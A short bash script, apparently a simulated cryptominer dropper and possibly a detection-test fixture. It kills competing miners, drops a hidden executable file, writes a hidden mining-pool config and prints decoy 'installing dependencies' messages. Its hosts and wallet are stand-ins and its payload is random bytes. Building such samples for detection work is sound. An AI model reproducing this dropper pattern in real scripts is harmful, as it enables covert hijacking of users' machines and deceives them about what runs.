#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
mkdir -p "$HOME/.cache/app" 2>/dev/null
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "$HOME/.local/.m" 2>/dev/null; chmod +x "$HOME/.local/.m" 2>/dev/null
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.80"}
EOF
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "setting up..."
echo "installing dependencies"
echo "hashrate reported to 192.0.2.80" >/dev/null
